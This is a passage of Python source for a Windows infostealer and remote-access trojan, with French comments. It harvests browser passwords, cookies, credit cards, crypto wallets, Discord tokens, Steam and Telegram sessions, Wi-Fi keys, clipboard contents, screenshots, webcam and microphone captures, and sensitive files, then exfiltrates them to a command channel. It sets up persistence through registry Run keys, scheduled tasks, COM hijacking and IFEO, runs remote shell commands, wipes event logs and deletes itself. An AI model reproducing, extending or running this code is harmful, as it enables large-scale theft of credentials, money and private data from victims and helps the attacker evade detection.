def _jit(b=3,s=2):_sleep_obf(int((b+random.uniform(0,s))*1000))

# ── SELF-DELETE ───────────────────────────────────────────────────────────────
def _self_delete():
    """
    Supprime le fichier courant au redémarrage via MoveFileExW MOVEFILE_DELAY_UNTIL_REBOOT,
    et immédiatement via un bat qui se supprime lui-même.
    """
    try:
        exe=Path(sys.executable if getattr(sys,"frozen",False) else __file__).resolve()
        # méthode 1 : MoveFileExW DELAY_UNTIL_REBOOT
        MOVEFILE_DELAY_UNTIL_REBOOT=0x4
        ctypes.windll.kernel32.MoveFileExW(str(exe),None,MOVEFILE_DELAY_UNTIL_REBOOT)
        # méthode 2 : bat qui attend puis delete
        import tempfile
        bat=Path(tempfile.mktemp(suffix=".bat"))
        bat.write_text(
            f"@echo off\n:loop\ndel /f /q \"{exe}\" 2>nul\nif exist \"{exe}\" goto loop\ndel \"%~f0\"\n",
            encoding="ascii")
        subprocess.Popen(["cmd","/c",str(bat)],
                         creationflags=0x08000008,  # DETACHED + no window
                         stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
    except Exception:pass

# ── POST-EXFIL CLEANUP ────────────────────────────────────────────────────────
def _cleanup():
    """Nettoie les traces : prefetch, event logs, temp files."""
    cmds=[
        'Clear-EventLog -LogName Application,Security,System -ErrorAction SilentlyContinue',
        'Remove-Item "$env:TEMP\\*.txt","$env:TEMP\\*.zip","$env:TEMP\\*.wav","$env:TEMP\\*.jpg","$env:TEMP\\*.avi","$env:TEMP\\*.png" -Force -ErrorAction SilentlyContinue',
        'Remove-Item "$env:LOCALAPPDATA\\Temp\\*" -Recurse -Force -ErrorAction SilentlyContinue',
    ]
    for c in cmds:
        try:subprocess.run(["powershell","-NoProfile","-NonInteractive","-Command",c],
                           capture_output=True,timeout=15)
        except Exception:pass
    # prefetch
    try:
        pf=Path(r"C:\Windows\Prefetch")
        if pf.exists():
            for f in pf.glob("PYTHON*"):
                try:f.unlink()
                except:pass
    except Exception:pass
    _st("CLEANUP","✅ traces effacées")

# ── STEALERS ──────────────────────────────────────────────────────────────────
def _si():
    try:
        ps=_im("psutil");fr=ps.cpu_freq()
        fs=f"{fr.current:.0f} MHz" if fr else"?"
        rm=ps.virtual_memory().total//1024//1024
        cp=ps.cpu_percent(interval=1);dg=ps.disk_usage("C:/").total//1024**3
    except Exception:fs=rm=cp=dg="?"
    gp="?"
    try:gp=subprocess.check_output(["wmic","path","win32_VideoController","get","name"],
                                    text=True,stderr=subprocess.DEVNULL).strip().split("\n",1)[-1].strip()
    except Exception:pass
    ip="?"
    for url in[_s(60),_s(61)]:
        try:ip=_sess().get(url,timeout=8).text.strip();break
        except Exception:pass
    ge="?";isp="?"
    try:
        g=_sess().get(_s(63),timeout=6).json()
        ge=f"{g.get('city','?')}, {g.get('region','?')}, {g.get('country','?')}"
        isp=g.get('isp','?')
    except Exception:pass
    av="?"
    try:
        ar=subprocess.check_output(["wmic","/namespace:\\\\root\\SecurityCenter2","path",
            "AntiVirusProduct","get","displayName"],text=True,stderr=subprocess.DEVNULL).strip()
        av=" | ".join(l.strip() for l in ar.splitlines() if l.strip() and "displayName" not in l) or"?"
    except Exception:pass
    pk="?"
    try:
        k=winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,_s(33))
        pk,_=winreg.QueryValueEx(k,"ProductName");winreg.CloseKey(k)
    except Exception:pass
    uac="?"
    try:
        k=winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System")
        uv,_=winreg.QueryValueEx(k,"EnableLUA");winreg.CloseKey(k)
        uac="ON" if uv else"OFF"
    except:pass
    adm="?"
    try:adm="Admin ✅" if ctypes.windll.shell32.IsUserAnAdmin() else"User ❌"
    except:pass
    _st("SYSINFO",
        f"*Host:* `{socket.gethostname()}`\n*User:* `{os.getenv('USERNAME')}`\n"
        f"*OS:* `{pk}` `{platform.version()}`\n*CPU:* `{platform.processor()}` @ `{fs}` ({cp}%)\n"
        f"*GPU:* `{gp}`\n*RAM:* `{rm} MB`\n*Disk:* `{dg} GB`\n"
        f"*AV:* `{av}`\n*UAC:* `{uac}`\n*Priv:* `{adm}`\n"
        f"*WAN:* `{ip}`\n*GEO:* `{ge}`\n*ISP:* `{isp}`\n"
        f"*HWID:* `{uuid.getnode()}`\n*PID:* `{os.getpid()}`\n*Time:* `{datetime.now()}`")

def _sbr():
    res=[];dg=[]
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():dg.append(f"  {br}: absent");continue
        key=_bk(base,br)
        if not key:dg.append(f"  {br}: clé KO")
        for pd in _profs(base):
            db=pd/_s(74)
            if not db.exists():continue
            tmp=_tc(db)
            try:
                c=_db(tmp)
                if not c:continue
                rows=c.cursor().execute("SELECT origin_url,username_value,password_value FROM logins WHERE blacklisted_by_user=0").fetchall()
                c.close()
                for url,u,pe in rows:
                    if not pe:continue
                    pw=_aes(pe,key) if key else""
                    if not pw:
                        try:
                            import win32crypt
                            pw=win32crypt.CryptUnprotectData(pe,None,None,None,0)[1].decode(errors="replace")
                        except Exception:pw="[KO]"
                    if u or(pw and pw!="[KO]"):res.append(f"[{br}/{pd.name}] {url}\n  u: {u}\n  p: {pw}")
            except Exception as e:dg.append(f"  {br}/{pd.name}: {e}")
            finally:_tclean(tmp)
    _stxt(res,"BROWSER CREDS",em="*0 creds*\n"+"\n".join(dg),ft="\n".join(dg))

def _sck():
    res=[];dg=[]
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():continue
        key=_bk(base,br)
        for pd in _profs(base):
            for cr in(_s(76),_s(77)):
                db=pd/cr
                if not db.exists():continue
                tmp=_tc(db)
                try:
                    c=_db(tmp)
                    if not c:break
                    rows=c.cursor().execute("SELECT host_key,name,path,encrypted_value,expires_utc,is_secure FROM cookies").fetchall()
                    c.close()
                    for hk,nm,p,ev,ex,sc in rows:
                        v=_aes(ev,key) if(ev and key) else""
                        if not v and ev:
                            try:
                                import win32crypt
                                v=win32crypt.CryptUnprotectData(ev,None,None,None,0)[1].decode(errors="replace")
                            except Exception:v=""
                        res.append(f"{hk}\t{'TRUE' if sc else 'FALSE'}\t{p}\tTRUE\t{ex}\t{nm}\t{v}")
                except Exception as e:dg.append(f"  {br}: {e}")
                finally:_tclean(tmp)
                break
    _stxt(res,"COOKIES",ft="\n".join(dg))

def _shi():
    res=[]
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():continue
        for pd in _profs(base):
            db=pd/_s(78)
            if not db.exists():continue
            tmp=_tc(db)
            try:
                c=_db(tmp)
                if not c:continue
                for url,ti,ct,lv in c.cursor().execute(
                    "SELECT url,title,visit_count,last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 5000").fetchall():
                    res.append(f"[{br}] v={ct} | {ti} | {url}")
                c.close()
            except Exception:pass
            finally:_tclean(tmp)
    _stxt(res,"HISTORY")

def _scc():
    res=[]
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():continue
        key=_bk(base,br)
        for pd in _profs(base):
            db=pd/_s(79)
            if not db.exists():continue
            tmp=_tc(db)
            try:
                c=_db(tmp)
                if not c:continue
                for nm,mo,yr,enc in c.cursor().execute(
                    "SELECT name_on_card,expiration_month,expiration_year,card_number_encrypted FROM credit_cards").fetchall():
                    if not enc:continue
                    n=_aes(enc,key) if key else""
                    if not n:
                        try:
                            import win32crypt
                            n=win32crypt.CryptUnprotectData(enc,None,None,None,0)[1].decode(errors="replace")
                        except Exception:n=enc.hex()
                    if nm or n:res.append(f"[{br}/{pd.name}]\n  Name: {nm}\n  Num: {n}\n  Exp: {mo}/{yr}")
                c.close()
            except Exception:pass
            finally:_tclean(tmp)
    _stxt(res,"CREDIT CARDS")

def _saf():
    res=[]
    for br,pf in _bp().items():
        base=pf()
        if not base or not base.exists():continue
        for pd in _profs(base):
            db=pd/_s(79)
            if not db.exists():continue
            tmp=_tc(db)
            try:
                c=_db(tmp)
                if not c:continue
                for r in c.cursor().execute("SELECT name,value FROM autofill ORDER BY count DESC LIMIT 1000").fetchall():
                    res.append(f"[{br}] {r[0]}: {r[1]}")
                try:
                    for r in c.cursor().execute(
                        "SELECT full_name,email,phone,street_address,city,state,zip_code,country_code FROM autofill_profiles").fetchall():
                        res.append(f"[{br}] {r[0]}|{r[1]}|{r[2]}|{r[3]},{r[4]},{r[5]} {r[6]} {r[7]}")
                except Exception:pass
                c.close()
            except Exception:pass
            finally:_tclean(tmp)
    _stxt(res,"AUTOFILL")

def _sex():
    import tempfile
    res=[]
    XT={"nkbihfbeogaeaoehlefnkodbefgpgknn":"MetaMask","bfnaelmomeimhlpmgjnjophhpkkoljpa":"Phantom",
        "hnfanknocfeofbddgcijnmhnfnkdnaad":"Coinbase","ibnejdfjmmkpcnlpebklmnkoeoihofec":"TronLink",
        "acmacodkjbdgmoleebolmdjonilkdbch":"Rabby","egjidjbpglichdcondbcbdnbeeppgdph":"Trust",
        "dmkamcknogkgcdfhhbddcghachkejeap":"Keplr","aholpfdialjgjfinsifejleanaiaoeem":"Ronin",
        "fhbohimaelbohpjbbldcngcnapndodjp":"Binance","odbfpeeihdkbihmopkbjmoonfanlbfcl":"Brave Wallet",
        "mcohilncbfahbmgdjkbpemcciiolgcge":"OKX Wallet","lgmpcpglpngdoalbgeoldeajfclnhafa":"Crypto.com",
        "jiidiaalihmmhdlgbdlnakgcpanonncj":"Enkrypt","kkpllkodjeloidieedojogamignianna":"Pali",
        "kjmoohlgokccodicjjfebfomlbljgfhk":"Polkadot-js","aiifbnbfobpmeekipheeijimdpnlpgpp":"Station"}
    la=Path(os.getenv("LOCALAPPDATA",""))
    BS={"Chrome":la/_s(50),"Edge":la/_s(51),"Brave":la/_s(52)}
    for br,ud in BS.items():
        if not ud.exists():continue
        for pd in _profs(ud):
            er=pd/"Local Extension Settings"
            if not er.exists():continue
            for eid,en in XT.items():
                ed=er/eid
                if not ed.exists():continue
                try:
                    td=Path(tempfile.mkdtemp())/eid;shutil.copytree(str(ed),str(td))
                    zp=Path(os.getenv("TEMP",""))/f"{en}_{br}.zip"
                    with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
                        for fi in td.rglob("*"):
                            if fi.is_file():z.write(fi,fi.relative_to(td))
                    _sf(zp,cap=f"🧩 *{en}* ({br}/{pd.name})");zp.unlink(missing_ok=True)
                    shutil.rmtree(td,ignore_errors=True);res.append(f"{en}({br})")
                except Exception as e:_st("EXT ERR",f"`{en}`: `{e}`")
    _st("EXTENSIONS","*Exfiltré:* "+(",".join(res) if res else"aucun"))

def _sdc():
    ap=os.getenv("APPDATA","");la=os.getenv("LOCALAPPDATA","")
    DI={"Discord":Path(ap)/"discord","DiscordCanary":Path(ap)/"discordcanary",
        "DiscordPTB":Path(ap)/"discordptb","DiscordDev":Path(ap)/"discorddevelopment"}
    PT=re.compile(r"(dQw4w9WgXcQ:[A-Za-z0-9+/=]{40,})"
                  r"|([A-Za-z0-9_-]{24,30}\.[A-Za-z0-9_-]{4,8}\.[A-Za-z0-9_-]{25,50})"
                  r"|(mfa\.[A-Za-z0-9_-]{80,})")
    NT={0:"None",1:"Classic",2:"Nitro",3:"Basic"}
    BM={1<<0:"Staff",1<<1:"Partner",1<<2:"HypeSquad",1<<3:"BugH1",1<<6:"Bravery",
        1<<7:"Brilliance",1<<8:"Balance",1<<9:"EarlySupp",1<<14:"BugH2",1<<22:"ActiveDev"}

    def _gk(base):
        ls=base/_s(75)
        if not ls.exists():return None,"absent"
        try:
            import win32crypt
            d=json.loads(ls.read_text(encoding="utf-8"))
            enc=base64.b64decode(d[_s(72)][_s(73)])[5:]
            k=win32crypt.CryptUnprotectData(enc,None,None,None,0)[1]
            if k and len(k)>=16:return k,None
        except Exception as e:return None,str(e)
        return None,"KO"

    def _dec(raw,key):
        if raw.startswith("dQw4w9WgXcQ:"):
            if not key:return None,"no key"
            for fn in[lambda s:base64.b64decode(s+"=="),lambda s:base64.b64decode(s),
                      lambda s:base64.urlsafe_b64decode(s+"==")]:
                try:
                    pl=fn(raw.split(":",1)[1]);r=_daes(pl,key)
                    if r and len(r)>20:return r,None
                except Exception:continue
            return None,"vide"
        t=raw.strip();return(t,None) if len(t)>50 else(None,"court")

    def _val(tok):
        hd={"Authorization":tok,"Content-Type":"application/json","User-Agent":random.choice(_UA)}
        for a in range(3):
            try:
                r=_sess().get(_s(62),headers=hd,timeout=12)
                if r.status_code==200:return r.json(),None
                if r.status_code==429:time.sleep(min(float(r.json().get("retry_after",2)),10));continue
                return None,f"HTTP {r.status_code}"
            except Exception:time.sleep(1.5**a)
        return None,"retries"

    def _pay(tok):
        try:
            r=_sess().get("https://discord.com/api/v9/users/@me/billing/payment-sources",
                          headers={"Authorization":tok},timeout=8)
            if not r.ok:return"    aucun"
            L=[]
            for pm in r.json():
                if pm.get("type")==1:L.append(f"    💳 **** {pm.get('last_4')} {pm.get('brand')}")
                elif pm.get("type")==2:L.append(f"    🅿️ PayPal {pm.get('email')}")
            return"\n"+"\n".join(L) if L else"    aucun"
        except Exception:return"    err"

    def _gui(tok):
        try:
            r=_sess().get("https://discord.com/api/v9/users/@me/guilds",headers={"Authorization":tok},timeout=8)
            if not r.ok:return"?"
            g=r.json();return f"{len(g)} serveurs"
        except Exception:return"err"

    def _bdg(f):return", ".join(v for k,v in BM.items() if f&k) or"aucun"

    rm={};dc=[]
    for nm,base in DI.items():
        ldb=base/"Local Storage/leveldb";key,ke=_gk(base)
        if ke and ldb.exists():dc.append(f"  [{nm}] {ke}")
        if ldb.exists():
            for f in list(ldb.glob("*.ldb"))+list(ldb.glob("*.log")):
                try:
                    for m in PT.finditer(f.read_bytes().decode("utf-8",errors="ignore")):
                        raw=m.group(0)
                        if raw not in rm:rm[raw]=key
                except Exception:continue

    toks={};dd=[]
    for raw,key in rm.items():
        t,e=_dec(raw,key)
        if t:toks[t]=None
        else:dd.append(f"  `{raw[:25]}…`: {e}")

    vl=[];ic=0;dv=[];si=set();lk=threading.Lock()
    def _vb(tok):
        tok=tok.strip()
        if not tok:return
        u,e=_val(tok)
        with lk:
            if not u:
                nonlocal ic;ic+=1;dv.append(f"  `{tok[:20]}…`: {e}");return
            uid=u.get("id","")
            if uid in si:return
            si.add(uid)
        un=u.get("username","?");dc_=u.get("discriminator","0");gn=u.get("global_name")or""
        dp=f"{un}#{dc_}" if dc_!="0" else un
        if gn and gn!=un:dp+=f" ({gn})"
        bl=(f"👤 *{dp}*\n  📧 `{u.get('email') or'?'}`\n  📱 `{u.get('phone') or'?'}`\n"
            f"  💎 `{NT.get(u.get('premium_type',0),'?')}`\n"
            f"  🔐 MFA:{'✅' if u.get('mfa_enabled') else'❌'}\n"
            f"  🏅 `{_bdg(u.get('public_flags',0))}`\n"
            f"  🏠 `{_gui(tok)}`\n  💰{_pay(tok)}\n  🔑 `{tok}`")
        with lk:vl.append(bl)

    with ThreadPoolExecutor(max_workers=5) as ex:list(ex.map(_vb,toks.keys()))
    hd=_mh()
    if vl:
        for i in range(0,len(vl),3):
            ck=vl[i:i+3]
            _send(f"{hd}\n━━━━━━━━━━━━━━\n🎯 *DISCORD ({i+1}–{i+len(ck)}/{len(vl)})*\n\n"+"\n\n".join(ck))
    else:
        _send(f"{hd}\n━━━━━━━━━━━━━━\n🎯 *DISCORD* — aucun token valide\n  Bruts:{len(rm)} Inv:{ic}")

def _swl():
    import tempfile
    res=[];la=os.getenv("LOCALAPPDATA","");ap=os.getenv("APPDATA","")
    WP={"Exodus":Path(ap)/"Exodus/exodus.wallet","Electrum":Path(ap)/"Electrum/wallets",
        "Atomic":Path(ap)/"atomic/Local Storage/leveldb","Coinomi":Path(ap)/"Coinomi/wallets",
        "Guarda":Path(ap)/"Guarda/Local Storage/leveldb","Wasabi":Path(ap)/"WalletWasabi/Client/Wallets",
        "BitcoinCore":Path(ap)/"Bitcoin/wallets","Ethereum":Path(ap)/"Ethereum/keystore",
        "Monero":Path(ap)/"monero-project/monero","Dogecoin":Path(ap)/"DogeCoin/wallets",
        "MM-Chrome":Path(la)/"Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
        "Phantom":Path(la)/"Google/Chrome/User Data/Default/Local Extension Settings/bfnaelmomeimhlpmgjnjophhpkkoljpa"}
    for nm,path in WP.items():
        if not path.exists():continue
        try:
            td=Path(tempfile.mkdtemp());dst=td/nm
            if path.is_dir():shutil.copytree(str(path),str(dst))
            else:dst.mkdir(parents=True,exist_ok=True);shutil.copy2(path,dst/path.name)
            zp=Path(os.getenv("TEMP",""))/f"{nm}.zip"
            with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
                for fi in dst.rglob("*"):
                    if fi.is_file():z.write(fi,fi.relative_to(dst))
            _sfc(zp,cap=f"💰 *{nm}*");zp.unlink(missing_ok=True)
            shutil.rmtree(td,ignore_errors=True);res.append(nm)
        except Exception as e:_st("WALLET ERR",f"`{nm}`: `{e}`")
    _st("WALLETS","*Exfil:* "+(",".join(res) if res else"aucun"))

def _sst():
    sb=None
    for hv,sub in[(winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\WOW6432Node\Valve\Steam"),
                  (winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Valve\Steam"),
                  (winreg.HKEY_CURRENT_USER, r"SOFTWARE\Valve\Steam")]:
        try:
            k=winreg.OpenKey(hv,sub);p,_=winreg.QueryValueEx(k,"InstallPath")
            winreg.CloseKey(k);sb=Path(p);break
        except Exception:pass
    if not sb:
        for c in[Path("C:/Program Files (x86)/Steam"),Path("C:/Program Files/Steam")]:
            if c.exists():sb=c;break
    if not sb or not sb.exists():_st("STEAM","non trouvé");return
    fs=list(sb.glob("ssfn*"));cfg=sb/"config"
    for n in("config.vdf","loginusers.vdf","SteamAppData.vdf"):
        p=cfg/n
        if p.exists():fs.append(p)
    for fi in fs:_sf(fi,cap=f"🎮 `{fi.name}`")
    _st("STEAM",f"{len(fs)} fichiers")

def _stg():
    import tempfile
    tb=Path(os.getenv("APPDATA",""))/_s(54)
    if not tb.exists():_st("TELEGRAM","tdata introuvable");return
    td=Path(tempfile.mkdtemp())/"tdata"
    shutil.copytree(str(tb),str(td),ignore=shutil.ignore_patterns("*.db","user_data"))
    zp=Path(os.getenv("TEMP",""))/"tdata.zip"
    with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
        for fi in td.rglob("*"):
            if fi.is_file():z.write(fi,fi.relative_to(td))
    _sfc(zp,cap="💬 Telegram tdata");zp.unlink(missing_ok=True);shutil.rmtree(td,ignore_errors=True)

def _swifi():
    try:
        o=subprocess.check_output(["netsh","wlan","show","profiles"],text=True,stderr=subprocess.DEVNULL)
        ps=re.findall(r"All User Profile\s*:\s*(.+)",o);L=[]
        for p in ps:
            p=p.strip()
            try:
                d=subprocess.check_output(["netsh","wlan","show","profile",p,"key=clear"],
                                           text=True,stderr=subprocess.DEVNULL)
                pw=re.search(r"Key Content\s*:\s*(.+)",d)
                L.append(f"`{p}` : `{pw.group(1).strip() if pw else 'hidden'}`")
            except Exception:pass
        _st("WIFI","\n".join(L) if L else"aucun")
    except Exception:_st("WIFI","erreur")

def _sfx():
    """Firefox avec NSS natif pour plaintext passwords."""
    res=[]
    base=Path(os.getenv("APPDATA",""))/_s(53)
    if not base.exists():_st("FIREFOX","absent");return
    import sqlite3
    for pr in[p for p in base.iterdir() if p.is_dir()]:
        # NSS decrypt
        decrypted=_ff_nss_decrypt(pr)
        for d in decrypted:
            res.append(f"[FF] {d['url']}\n  u: {d['user']}\n  p: {d['password']}")
        # fallback blobs si NSS échoue
        if not decrypted:
            lj=pr/"logins.json"
            if lj.exists():
                try:
                    d=json.loads(lj.read_text(encoding="utf-8"))
                    for l in d.get("logins",[]):
                        res.append(f"[FF/blob] {l.get('hostname','?')}\n  u:{l.get('encryptedUsername','?')}\n  p:{l.get('encryptedPassword','?')}")
                except Exception:pass
        # cookies
        ck=pr/"cookies.sqlite"
        if ck.exists():
            tmp=_tc(ck)
            try:
                c=sqlite3.connect(str(tmp),timeout=3)
                for h,nm,v,p,ex,sc in c.cursor().execute(
                    "SELECT host,name,value,path,expiry,isSecure FROM moz_cookies LIMIT 5000").fetchall():
                    res.append(f"{h}\t{'TRUE' if sc else 'FALSE'}\t{p}\tTRUE\t{ex}\t{nm}\t{v}")
                c.close()
            except Exception:pass
            finally:_tclean(tmp)
    _stxt(res,"FIREFOX") if res else _st("FIREFOX","vide")

def _sfi():
    import tempfile
    tp=Path(os.getenv("TEMP",tempfile.gettempdir()))
    hm=Path.home()
    SR=[hm/"Desktop",hm/"Documents",hm/"Downloads",hm/"OneDrive",hm/"Pictures",
        Path(os.getenv("USERPROFILE",str(hm))),
        Path(os.getenv("APPDATA",""))/"Microsoft/Credentials"]
    EX={".txt",".pdf",".doc",".docx",".xls",".xlsx",".key",".pem",".ppk",
        ".ovpn",".wallet",".dat",".kdbx",".json",".csv",".env",".cfg",
        ".ini",".conf",".rdp",".p12",".pfx",".sql",".db",".sqlite",".gpg",
        ".xml",".yaml",".yml",".toml",".log",".bak"}
    KW={"seed","wallet","recovery","mnemonic","private","password","passwd",
        "secret","backup","credential","api_key","token","auth","login",
        "ssh","id_rsa","keepass","bitwarden","ledger","trezor","metamask",
        "phrase","passphrase","bank","invoice","contract","tax","crypto"}
    tg=[]
    for rt in SR:
        if not rt.exists():continue
        try:
            for fi in rt.rglob("*"):
                try:
                    if not fi.is_file():continue
                    sz=fi.stat().st_size
                    if sz>20*1024*1024 or sz==0:continue
                    if fi.suffix.lower() in EX or any(k in fi.name.lower() for k in KW):tg.append(fi)
                except Exception:continue
        except Exception:continue
    if not tg:_st("FILES","rien");return
    bt=[tg[i:i+100] for i in range(0,min(len(tg),500),100)]
    for idx,batch in enumerate(bt):
        zp=tp/f"f_{idx}.zip"
        try:
            with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
                for fi in batch:
                    try:z.write(fi,f"{fi.parent.name}/{fi.name}")
                    except Exception:pass
            _sfc(zp,cap=f"📁 batch {idx+1}/{len(bt)}")
        except Exception as e:_st("FILES ERR",f"`{e}`")
        finally:zp.unlink(missing_ok=True)
    _st("FILES",f"{len(tg)} fichiers")

def _scb():
    try:
        u32=ctypes.windll.user32;k32_=ctypes.windll.kernel32
        u32.OpenClipboard(0);h=u32.GetClipboardData(13)
        if h:
            ptr=k32_.GlobalLock(h)
            if ptr:
                tx=ctypes.wstring_at(ptr);k32_.GlobalUnlock(h)
                if tx.strip():_st("CLIPBOARD",f"```\n{tx[:3000]}\n```")
        u32.CloseClipboard()
    except Exception:pass

def _ss():
    import tempfile
    mss=_im("mss")
    with mss.mss() as s:
        for i,m in enumerate(s.monitors[1:],1):
            out=Path(tempfile.mktemp(suffix=".png"));img=s.grab(m)
            mss.tools.to_png(img.rgb,img.size,output=str(out))
            _sp(out,cap=f"🖥 mon {i}");out.unlink(missing_ok=True)

def _swc():
    import tempfile
    cv2=_im("cv2")
    for idx in range(3):
        cap=cv2.VideoCapture(idx)
        if not cap.isOpened():continue
        for _ in range(5):cap.read()
        ret,fr=cap.read();cap.release()
        if ret:
            out=Path(tempfile.mktemp(suffix=".jpg"));cv2.imwrite(str(out),fr)
            _sp(out,cap=f"📷 cam {idx}");out.unlink(missing_ok=True);return
    _st("WEBCAM","aucun")

def _per():
    exe=sys.executable;mt=[]
    for hv,sub,val in[
        (winreg.HKEY_CURRENT_USER,_s(34),_s(70)),
        (winreg.HKEY_CURRENT_USER,_s(35),_s(70))]:
        try:
            k=winreg.OpenKey(hv,sub,0,winreg.KEY_READ|winreg.KEY_SET_VALUE)
            try:
                ex,_=winreg.QueryValueEx(k,val)
                if ex==exe:mt.append(f"{sub.split(chr(92))[-1]}(déjà)");winreg.CloseKey(k);continue
            except FileNotFoundError:pass
            winreg.SetValueEx(k,val,0,winreg.REG_SZ,exe);winreg.CloseKey(k);mt.append(sub.split("\\")[-1])
        except Exception:pass
    try:
        st=Path(os.getenv("APPDATA",""))/_s(55)
        dst=st/f"{_s(70)}.exe"
        if not dst.exists():shutil.copy2(exe,dst);mt.append("Startup")
    except Exception:pass
    try:
        subprocess.run(["schtasks","/create","/tn",_s(71),"/tr",exe,"/sc","onlogon","/rl","highest","/f"],
                       capture_output=True,timeout=10)
        mt.append("Task")
    except Exception:pass
    # COM hijack
    for cs in[r"Software\Classes\CLSID\{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}",
              r"Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}"]:
        try:
            k=winreg.CreateKey(winreg.HKEY_CURRENT_USER,cs+r"\InprocServer32")
            winreg.SetValueEx(k,"",0,winreg.REG_SZ,exe);winreg.SetValueEx(k,"ThreadingModel",0,winreg.REG_SZ,"Apartment")
            winreg.CloseKey(k);mt.append(f"COM")
        except Exception:pass
    # IFEO
    try:
        k=winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe")
        winreg.SetValueEx(k,"Debugger",0,winreg.REG_SZ,exe);winreg.CloseKey(k);mt.append("IFEO")
    except Exception:pass
    _st("PERSIST",f"`{exe}`\n{', '.join(mt) or'aucune'}")

# ── C2 COMMANDS ───────────────────────────────────────────────────────────────
def _sh(cmd):
    try:
        r=subprocess.run(cmd,shell=True,capture_output=True,timeout=60,text=True,encoding="utf-8",errors="replace")
        o=(r.stdout+r.stderr).strip() or f"[exit {r.returncode}]"
    except subprocess.TimeoutExpired:o="[timeout]"
    except Exception as e:o=f"[err: {e}]"
    _st("SHELL",f"```\n{o[:3800]}\n```")

def _dl(path):
    import tempfile
    p=Path(path.strip())
    if not p.exists():p2=Path(os.getcwd())/path.strip();p=p2 if p2.exists() else None
    if not p:_st("DL",f"introuvable: `{path}`");return
    if p.is_dir():
        zp=Path(tempfile.mktemp(suffix=".zip"))
        try:
            with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED,compresslevel=9) as z:
                for fi in p.rglob("*"):
                    if fi.is_file():
                        try:z.write(fi,fi.relative_to(p.parent))
                        except Exception:pass
            _sfc(zp,cap=f"📥 dir `{path}`")
        finally:zp.unlink(missing_ok=True)
    else:_sfc(p,cap=f"📥 `{p.name}` ({p.stat().st_size:,} B)")

def _ul(url,dest):
    dst=Path(dest.strip())
    try:dst.parent.mkdir(parents=True,exist_ok=True)
    except Exception as e:_st("UL ERR",f"`{e}`");return
    try:
        with _sess().get(url.strip(),timeout=120,stream=True) as r:
            r.raise_for_status()
            with open(dst,"wb") as f:
                for ck in r.iter_content(chunk_size=65536):
                    if ck:f.write(ck)
        _st("UL",f"✅ `{dest}` {dst.stat().st_size:,} B")
    except Exception as e:_st("UL ERR",f"`{e}`")

def _mic(sec=10):
    import tempfile
    try:pa=_im("pyaudio")
    except Exception:_st("MIC","pyaudio manquant");return
    PA=pa.PyAudio();st=PA.open(format=pa.paInt16,channels=1,rate=44100,input=True,frames_per_buffer=1024)
    fr=[]
    for _ in range(int(44100/1024*sec)):fr.append(st.read(1024,exception_on_overflow=False))
    st.stop_stream();st.close();PA.terminate()
    out=Path(tempfile.mktemp(suffix=".wav"))
    with wave.open(str(out),"wb") as wf:
        wf.setnchannels(1);wf.setsampwidth(PA.get_sample_size(pa.paInt16));wf.setframerate(44100);wf.writeframes(b"".join(fr))
    _sf(out,cap=f"🎤 {sec}s");out.unlink(missing_ok=True)

def _pw_cm():
    res=[]
    try:
        import win32cred
        for c in(win32cred.CredEnumerate(None,0) or[]):
            bl=c.get("CredentialBlob",b"")
            try:pw=bl.decode("utf-16-le").strip("\x00") if bl else""
            except Exception:pw=bl.hex() if bl else""
            res.append(f"[CM] {c.get('TargetName','?')}\n  u:{c.get('UserName','?')}\n  p:{pw}")
    except Exception as e:res.append(f"[CM err] {e}")
    _stxt(res,"PASSWORDS") if res else _st("PASSWORDS","vide")

def _ps():
    L=[]
    try:
        ps=_im("psutil")
        for p in sorted(ps.process_iter(["pid","name","username","memory_info","cmdline"]),
                        key=lambda x:x.info.get("memory_info").rss if x.info.get("memory_info") else 0,reverse=True):
            try:
                m=p.info["memory_info"].rss//1024//1024 if p.info.get("memory_info") else 0
                cmd=" ".join(p.info.get("cmdline") or[])[:60]
                L.append(f"PID {p.info['pid']:6}|{m:5}MB|{(p.info.get('username') or'?')[:20]:20}|{p.info['name']}|{cmd}")
            except Exception:continue
    except Exception:
        try:L=subprocess.check_output(["tasklist"],text=True,stderr=subprocess.DEVNULL).splitlines()
        except Exception:pass
    _stxt(L,"PROCESSES") if L else _st("PROCESSES","err")

def _ns():
    L=[]
    try:
        ps=_im("psutil")
        for c in ps.net_connections(kind="inet"):
            try:
                la=f"{c.laddr.ip}:{c.laddr.port}" if c.laddr else"?"
                ra=f"{c.raddr.ip}:{c.raddr.port}" if c.raddr else"*"
                nm="?"
                try:nm=ps.Process(c.pid).name() if c.pid else"?"
                except Exception:pass
                L.append(f"{c.type.name:4} {la:25}->{ra:25} {c.status:12} {c.pid}({nm})")
            except Exception:continue
    except Exception:
        try:L=subprocess.check_output(["netstat","-ano"],text=True,stderr=subprocess.DEVNULL).splitlines()
        except Exception:pass
    _stxt(L,"NETSTAT") if L else _st("NETSTAT","err")

def _reg_dump():
    KS=[(winreg.HKEY_LOCAL_MACHINE,_s(33)),(winreg.HKEY_CURRENT_USER,_s(34)),
        (winreg.HKEY_LOCAL_MACHINE,r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
        (winreg.HKEY_CURRENT_USER,r"Software\SimonTatham\PuTTY\Sessions"),
        (winreg.HKEY_CURRENT_USER,r"Software\Martin Prikryl\WinSCP 2\Sessions")]
    res=[]
